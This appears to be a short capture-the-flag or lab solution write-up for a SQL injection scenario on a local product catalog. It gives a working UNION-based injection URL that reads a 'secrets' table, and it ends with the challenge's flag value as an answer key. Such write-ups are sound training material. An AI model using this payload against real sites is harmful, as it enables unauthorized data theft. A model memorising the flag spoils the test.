# Scenario 001 — Classic GET-parameter SQL injection

**Category:** sql-injection · **Difficulty:** easy · **Mode:** black-box · **Port:** 8001

## Recon
- Application is a small product catalog at `/?q=...`.
- Quoting the query with a single quote yields a SQL syntax error → confirmed concatenation.

## Exploit (UNION-based)
The `products` table has 4 columns. Discover with `ORDER BY` then UNION-leak from `secrets`:

```
http://localhost:8001/?q=' UNION SELECT id, name, value, 0 FROM secrets-- -
```

The flag value renders in the result table.

## Flag
```
FLAG{63ee2ad407791000e03046957400f72d}
```
